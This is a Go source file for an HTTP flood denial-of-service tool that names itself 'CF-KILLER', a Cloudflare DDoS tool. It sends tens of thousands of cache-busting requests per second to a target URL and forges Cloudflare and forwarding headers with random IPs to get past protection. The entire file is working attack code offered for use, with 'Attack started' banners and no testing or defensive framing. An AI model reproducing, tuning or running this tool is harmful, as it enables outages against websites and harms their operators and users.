package main

import (
    "crypto/tls"
    "crypto/rand"
    "encoding/hex"
    "flag"
    "fmt"
    "log"
    "net"
    "net/http"
    "net/url"
    "os"
    "os/signal"
    "runtime"
    "strconv"
    "strings"
    "sync"
    "sync/atomic"
    "syscall"
    "time"
    
    "github.com/valyala/fasthttp"
    "golang.org/x/net/http2"
)

// ========== CONFIG ==========
var (
    targetUrl   string
    targetRps   int
    useHttp2    bool
)

// Stats
var (
    totalRequests uint64
    startTime     time.Time
    running       bool = true
)

// User Agents
var userAgents = []string{
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0",
}

func init() {
    flag.StringVar(&targetUrl, "url", "", "Target URL (required)")
    flag.IntVar(&targetRps, "rps", 50000, "Target RPS (default 50000)")
    flag.BoolVar(&useHttp2, "http2", true, "Use HTTP/2 (default true)")
    flag.Parse()
    
    if targetUrl == "" {
        fmt.Printf(`
\x1b[31m[CF-KILLER] Cloudflare DDoS Tool - 50k+ RPS (Golang)\x1b[0m
Usage: ./cfkiller -url <target> -rps <target> -http2=true

Example: ./cfkiller -url https://target.com -rps 50000

Features:
  - No proxy required (direct connection)
  - No threads (uses goroutines)
  - Infinity time (runs until Ctrl+C)
  - 50k+ RPS on 1 CPU core
  
Requirements:
  - 1 CPU core (GOMAXPROCS=1)
  - Run: go build cfkiller.go && ./cfkiller
        `)
        os.Exit(1)
    }
    
    // Force single core for maximum performance
    runtime.GOMAXPROCS(1)
    
    // Parse URL
    parsed, err := url.Parse(targetUrl)
    if err != nil {
        log.Fatal("Invalid URL:", err)
    }
    if parsed.Scheme == "" {
        targetUrl = "https://" + targetUrl
    }
}

// ========== HELPER FUNCTIONS ==========
func randomString(n int) string {
    bytes := make([]byte, n/2+1)
    rand.Read(bytes)
    return hex.EncodeToString(bytes)[:n]
}

func randomIP() string {
    return fmt.Sprintf("%d.%d.%d.%d", 
        randInt(1, 255), randInt(1, 255), 
        randInt(1, 255), randInt(1, 255))
}

func randInt(min, max int) int {
    return min + int(time.Now().UnixNano()%int64(max-min+1))
}

// Cloudflare bypass headers
func generateHeaders() map[string]string {
    return map[string]string{
        "User-Agent":       userAgents[randInt(0, len(userAgents)-1)],
        "Accept":           "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8",
        "Accept-Language":  "en-US,en;q=0.9",
        "Accept-Encoding":  "gzip, deflate, br",
        "Cache-Control":    "no-cache, no-store, must-revalidate",
        "Pragma":           "no-cache",
        "Connection":       "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest":   "document",
        "Sec-Fetch-Mode":   "navigate",
        "Sec-Fetch-Site":   "none",
        "CF-Connecting-IP": randomIP(),
        "CF-Ray":           randomString(16) + "-" + []string{"LHR", "CDG", "FRA", "SIN", "HKG"}[randInt(0, 4)],
        "CF-Visitor":       `{"scheme":"https"}`,
        "X-Forwarded-For":  randomIP(),
        "X-Real-IP":        randomIP(),
        "True-Client-IP":   randomIP(),
    }
}

// ========== HTTP/2 CLIENT (Maximum Performance) ==========
type H2Client struct {
    client *http.Client
    tr     *http2.Transport
    url    string
}

func newH2Client(targetUrl string) *H2Client {
    // Custom dialer with optimized settings
    dialer := &net.Dialer{
        Timeout:   3 * time.Second,
        KeepAlive: 30 * time.Second,
    }
    
    tr := &http2.Transport{
        AllowHTTP: false,
        DialTLS: func(network, addr string, cfg *tls.Config) (net.Conn, error) {
            cfg = &tls.Config{
                InsecureSkipVerify: true,
                MinVersion:         tls.VersionTLS12,
                MaxVersion:         tls.VersionTLS13,
                CipherSuites: []uint16{
                    tls.TLS_AES_256_GCM_SHA384,
                    tls.TLS_CHACHA20_POLY1305_SHA256,
                    tls.TLS_AES_128_GCM_SHA256,
                    tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
                },
                CurvePreferences: []tls.CurveID{
                    tls.X25519,
                    tls.CurveP256,
                },
            }
            return tls.DialWithDialer(dialer, network, addr, cfg)
        },
        DisableCompression: false,
        MaxHeaderListSize:  10 << 20,
    }
    
    client := &http.Client{
        Transport: tr,
        Timeout:   5 * time.Second,
    }
    
    return &H2Client{client: client, tr: tr, url: targetUrl}
}

func (c *H2Client) SendRequest() error {
    path := "/?" + randomString(16) + "=" + randomString(16) + "&_=" + strconv.FormatInt(time.Now().UnixNano(), 10)
    req, err := http.NewRequest("GET", c.url+path, nil)
    if err != nil {
        return err
    }
    
    headers := generateHeaders()
    for k, v := range headers {
        req.Header.Set(k, v)
    }
    
    resp, err := c.client.Do(req)
    if err == nil {
        resp.Body.Close()
    }
    return err
}

// ========== FAST HTTP CLIENT (HTTP/1.1 Fallback) ==========
type FastClient struct {
    client *fasthttp.Client
    url    string
}

func newFastClient(targetUrl string) *FastClient {
    client := &fasthttp.Client{
        MaxConnsPerHost:           100000,
        MaxIdleConnDuration:       60 * time.Second,
        MaxConnDuration:           60 * time.Second,
        ReadTimeout:               3 * time.Second,
        WriteTimeout:              3 * time.Second,
        MaxResponseBodySize:       1024,
        DisableHeaderNamesNormalizing: true,
        Dial: func(addr string) (net.Conn, error) {
            return fasthttp.DialTimeout(addr, 3*time.Second)
        },
    }
    
    return &FastClient{client: client, url: targetUrl}
}

func (c *FastClient) SendRequest() error {
    req := fasthttp.AcquireRequest()
    resp := fasthttp.AcquireResponse()
    defer fasthttp.ReleaseRequest(req)
    defer fasthttp.ReleaseResponse(resp)
    
    req.SetRequestURI(c.url + "/?" + randomString(16) + "=" + randomString(16) + "&_=" + strconv.FormatInt(time.Now().UnixNano(), 10))
    req.Header.SetMethod("GET")
    
    headers := generateHeaders()
    for k, v := range headers {
        req.Header.Set(k, v)
    }
    
    return c.client.Do(req, resp)
}

// ========== STATS REPORTER ==========
func statsReporter(stopChan <-chan struct{}) {
    ticker := time.NewTicker(1 * time.Second)
    defer ticker.Stop()
    
    var lastTotal uint64 = 0
    
    for {
        select {
        case <-stopChan:
            return
        case <-ticker.C:
            elapsed := time.Since(startTime).Seconds()
            current := atomic.LoadUint64(&totalRequests)
            rps := float64(current) / elapsed
            currentRps := int(float64(current-lastTotal) / 1.0)
            lastTotal = current
            
            fmt.Printf("\r\x1b[36m[RPS: %.0f] [Current: %d RPS] Total: %d reqs | Elapsed: %.0fs\x1b[0m", 
                rps, currentRps, current, elapsed)
        }
    }
}

// ========== WORKER POOL ==========
func workerPool(client interface{}, rpsPerWorker int, workerId int, wg *sync.WaitGroup, stopChan <-chan struct{}) {
    defer wg.Done()
    
    // Calculate interval between requests
    interval := time.Second / time.Duration(rpsPerWorker)
    
    // Use ticker for precise timing
    ticker := time.NewTicker(interval)
    defer ticker.Stop()
    
    for {
        select {
        case <-stopChan:
            return
        case <-ticker.C:
            var err error
            if useHttp2 {
                err = client.(*H2Client).SendRequest()
            } else {
                err = client.(*FastClient).SendRequest()
            }
            
            if err == nil {
                atomic.AddUint64(&totalRequests, 1)
            }
        }
    }
}

// ========== MAIN ==========
func main() {
    fmt.Printf("\x1b[31m[DoS Tool(Golang)\x1b[0m\n")
    fmt.Printf("Target: %s\n", targetUrl)
    fmt.Printf("Target RPS: %d\n", targetRps)
    fmt.Printf("HTTP/2: %v\n", useHttp2)
    fmt.Printf("CPU Cores: %d (1 core mode)\n\n", runtime.GOMAXPROCS(0))
    
    // Create clients (1 per goroutine for better performance)
    var clients []interface{}
    for i := 0; i < 1000; i++ {
        if useHttp2 {
            clients = append(clients, newH2Client(targetUrl))
        } else {
            clients = append(clients, newFastClient(targetUrl))
        }
    }
    
    // Calculate optimal number of goroutines
    // For 50k RPS, each goroutine needs to send ~50 RPS
    // So we need ~1000 goroutines
    goroutines := 1000
    rpsPerGoroutine := targetRps / goroutines
    if rpsPerGoroutine < 1 {
        rpsPerGoroutine = 1
        goroutines = targetRps
    }
    
    fmt.Printf("Workers: %d goroutines\n", goroutines)
    fmt.Printf("RPS per worker: %d\n", rpsPerGoroutine)
    fmt.Printf("\n\x1b[33m[!] Attack started! Press Ctrl+C to stop...\x1b[0m\n\n")
    
    startTime = time.Now()
    
    var wg sync.WaitGroup
    stopChan := make(chan struct{})
    statsStopChan := make(chan struct{})
    
    // Start stats reporter
    go statsReporter(statsStopChan)
    
    // Start worker pool
    for i := 0; i < goroutines; i++ {
        wg.Add(1)
        go workerPool(clients[i%len(clients)], rpsPerGoroutine, i, &wg, stopChan)
    }
    
    // Handle interrupt signal (Ctrl+C)
    sigChan := make(chan os.Signal, 1)
    signal.Notify(sigChan, syscall.SIGINT, syscall.SIGTERM)
    <-sigChan
    
    // Stop everything
    fmt.Printf("\n\n\x1b[33m[!] Stopping attack...\x1b[0m\n")
    close(stopChan)
    wg.Wait()
    close(statsStopChan)
    
    // Final stats
    elapsed := time.Since(startTime).Seconds()
    finalTotal := atomic.LoadUint64(&totalRequests)
    avgRps := float64(finalTotal) / elapsed
    
    fmt.Printf("\n\x1b[32m[+] Attack Finished!\x1b[0m\n")
    fmt.Printf("\x1b[32m[+] Total Requests: %d\x1b[0m\n", finalTotal)
    fmt.Printf("\x1b[33m[+] Average RPS: %.0f\x1b[0m\n", avgRps)
    fmt.Printf("\x1b[31m[+] Target RPS: %d (%.1f%% achieved)\x1b[0m\n", targetRps, (avgRps/float64(targetRps))*100)
    fmt.Printf("\x1b[36m[+] Duration: %.0f seconds\x1b[0m\n", elapsed)
}